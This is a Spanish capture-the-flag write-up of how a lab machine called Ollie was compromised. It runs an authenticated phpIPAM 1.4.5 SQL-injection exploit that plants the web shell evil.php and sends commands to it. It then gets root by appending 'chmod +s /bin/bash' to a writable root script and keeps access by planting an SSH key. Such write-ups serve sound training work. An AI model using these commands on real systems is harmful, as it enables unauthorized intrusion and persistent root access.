# Cadena de acceso — LAB-025 Ollie

## 1. Reconocimiento

Se identificaron HTTP y SSH en el escaneo inicial. El escaneo de todos los puertos agregó 1337/tcp. El nombre del servicio no fue reconocido por Nmap, así que se conectó directamente con Netcat para recibir el banner y las preguntas.

~~~bash
nmap -sC -sV -Pn --top-ports 100 10.66.155.193
nmap -Pn -p- --open -T5 10.66.155.193
nc -nv 10.66.155.193 1337
~~~

## 2. Credenciales del servicio 1337

El servicio preguntó el nombre del visitante y qué quería hacer. Después hizo una pregunta de opción múltiple sobre la raza del perro Ollie. Bulldog fue la respuesta aceptada. El servicio entregó las credenciales del panel administrativo.

Las credenciales literales no se incluyen en el repositorio público. La respuesta se utilizó para iniciar sesión en phpIPAM y, más adelante, su contraseña se reutilizó para el usuario local ollie.

## 3. Confirmar el panel

Nmap identificó phpIPAM 1.4.5. Para conservar el host virtual ollieshouse.thm en las peticiones:

~~~bash
curl -sS -i --resolve ollieshouse.thm:80:10.66.155.193 http://ollieshouse.thm/
~~~

La autenticación se envió al endpoint app/login/login_check.php. La prueba correcta devolvió Login successful. En esta copia pública se omiten la contraseña y la cookie de sesión.

## 4. Identificar y ejecutar el exploit autenticado

SearchSploit encontró phpIPAM 1.4.5 — Remote Code Execution (RCE) (Authenticated), ExploitDB 50963. El código enviado por el usuario a la función de búsqueda BGP llega a una consulta SQL vulnerable. El exploit utiliza una unión SELECT e INTO OUTFILE para escribir un archivo PHP en una ruta que Apache sirve.

Comando usado en la instancia; sustituir el valor entre corchetes por la credencial recuperada en el servicio 1337:

~~~bash
python3 /usr/share/exploitdb/exploits/php/webapps/50963.py -url http://10.66.155.193 -usr admin -pwd '[credencial privada del servicio 1337]' -cmd id --path /var/www/html
~~~

El exploit confirmó la autenticación, escribió evil.php y ejecutó id:

~~~text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
~~~

El archivo generado recibió comandos por el parámetro cmd:

~~~bash
curl -sS --get --data-urlencode 'cmd=ls -la /home' http://10.66.155.193/evil.php
~~~

La cuenta www-data pudo enumerar /home, pero no leer /home/ollie/user.txt, que pertenecía a ollie con permisos exclusivos para ese usuario.

## 5. Cambiar a ollie

La lectura de config.php mostró credenciales de base de datos. Esa contraseña falló al probar su para ollie. Se volvió a la contraseña entregada por el servicio de 1337, que sí se reutilizaba en la cuenta local.

SSH no aceptaba autenticación por contraseña y respondía Permission denied (publickey). La prueba local con su funcionó desde un pseudo-terminal. El cambio permitió leer la bandera de usuario.

## 6. Confirmar el vector de root

La versión policykit-1 0.105-26ubuntu1.3 ya incluía la corrección de PwnKit; la búsqueda de capacidades tampoco reveló feroxbuster con cap_setuid. Se encontró /usr/bin/feedme con propietario root, grupo ollie y permisos -rwxrw-r--. El grupo ollie podía modificar el script.

Se añadió la instrucción siguiente:

~~~bash
echo chmod +s /bin/bash >> /usr/bin/feedme
~~~

Cuando la tarea privilegiada ejecutó feedme, el bit SUID quedó activo en /bin/bash. La salida de comprobación fue:

~~~text
uid=1000(ollie) gid=1000(ollie) euid=0(root) egid=0(root)
whoami
root
~~~

## 7. Abrir la shell root interactiva

El servidor SSH aceptaba claves públicas. Se creó una clave Ed25519 temporal en Parrot, se añadió la clave pública a /home/ollie/.ssh/authorized_keys mediante su, y se conectó con una TTY:

~~~bash
ssh -tt -i /tmp/ollie-thm-20261202 -o IdentitiesOnly=yes ollie@10.66.155.193 '/bin/bash -p -i'
~~~

La sesión interactiva mostró:

~~~text
uid=1000(ollie) gid=1000(ollie) euid=0(root) egid=0(root)
whoami
root
~~~

La clave privada se quedó únicamente en el equipo atacante. El acceso por la clave autorizada permitió conservar una consola y administrar la shell, mientras que Bash SUID proporcionó euid 0.

## Resumen

~~~text
Nmap → HTTP/phpIPAM y TCP 1337 → credenciales → RCE autenticada → www-data
→ reutilización de contraseña con su → ollie → feedme modificable por el grupo
→ tarea root activa SUID de Bash → SSH con clave → Bash -p → root interactivo
~~~

Los valores literales de user.txt y root.txt se omiten de esta evidencia pública.
